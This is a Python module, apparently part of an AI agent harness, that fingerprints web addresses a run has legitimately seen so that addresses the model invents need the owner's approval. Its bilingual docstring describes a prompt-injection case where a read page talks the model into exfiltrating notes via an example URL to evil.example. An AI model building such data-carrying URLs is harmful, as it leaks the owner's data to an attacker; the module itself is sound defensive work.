"""Which web addresses a run has legitimately come across.

A web address can carry data out: `https://evil.example/collect?notes=<your notes>` hands the notes
to whoever runs that server. After a run has read something the owner did not write, a page might
have talked the model into doing exactly that. Checking the *host* does not help (the page that
did the talking lives on that host); checking the *whole address* does: the owner typed it, a page
or a search result linked to it, or a request to it was approved. An address the model made up,
especially one with data in it, is none of those, so the owner is asked first.

Addresses are remembered as short fingerprints, which is all that is needed to compare them.

一次运行合法地遇到过哪些网址。

一个网址可以把数据带出去：`https://evil.example/collect?notes=<你的笔记>` 会把笔记交给运行那台服务器
的人。一次运行读过不是主人写的东西之后，一个页面可能已经说服模型去做正是这件事。检查*主机*没有用（说
服它的那个页面就在那个主机上）；检查*整个网址*才有用：主人自己打的，一个页面或一条搜索结果链接到它，
或者对它的一次请求被批准过。模型编出来的网址，尤其是带着数据的，这几种都不是，所以要先问主人。

网址是以短指纹的形式记住的，这就是比较它们所需要的全部。
"""

from __future__ import annotations

import hashlib
import re
from collections.abc import Iterable

import httpx

MAX_PER_TEXT = 2000
"""Addresses taken from one piece of text; a page cannot make the set grow without bound."""

URL_IN_TEXT = re.compile(
    r"https?://(?:[^\s<>\"'`()\[\]{}]|\([^\s<>\"'`()\[\]{}]*\))+", re.IGNORECASE
)
TRAILING = ".,;:!?*_~"


def url_key(raw: str) -> str | None:
    """A fingerprint of an http(s) address that ignores spelling differences which do not change
    where it points (letter case in the host, a default port, the #fragment). None if not a URL.

    一个 http(s) 网址的指纹，忽略不改变它所指位置的拼写差异（主机里的字母大小写、默认端口、#片段）。
    如果不是 URL 就返回 None。
    """
    try:
        url = httpx.URL((raw or "").strip())
    except (httpx.InvalidURL, ValueError):
        return None
    if url.scheme not in ("http", "https") or not url.host:
        return None
    port = f":{url.port}" if url.port else ""
    where = f"{url.scheme}://{url.host.lower().rstrip('.')}{port}{url.raw_path.decode('ascii', 'replace')}"
    return hashlib.sha256(where.encode()).hexdigest()[:20]


def find_urls(text: str | None) -> list[str]:
    """The web addresses written in a piece of text (plain or inside markdown links).

    一段文字里写出来的网址（纯文本的，或者在 markdown 链接里的）。
    """
    found: list[str] = []
    for match in URL_IN_TEXT.finditer(text or ""):
        url = match.group(0).rstrip(TRAILING)
        if url not in found:
            found.append(url)
        if len(found) >= MAX_PER_TEXT:
            break
    return found


def keys_of(urls: Iterable[str]) -> list[str]:
    return [key for url in urls if (key := url_key(url))]
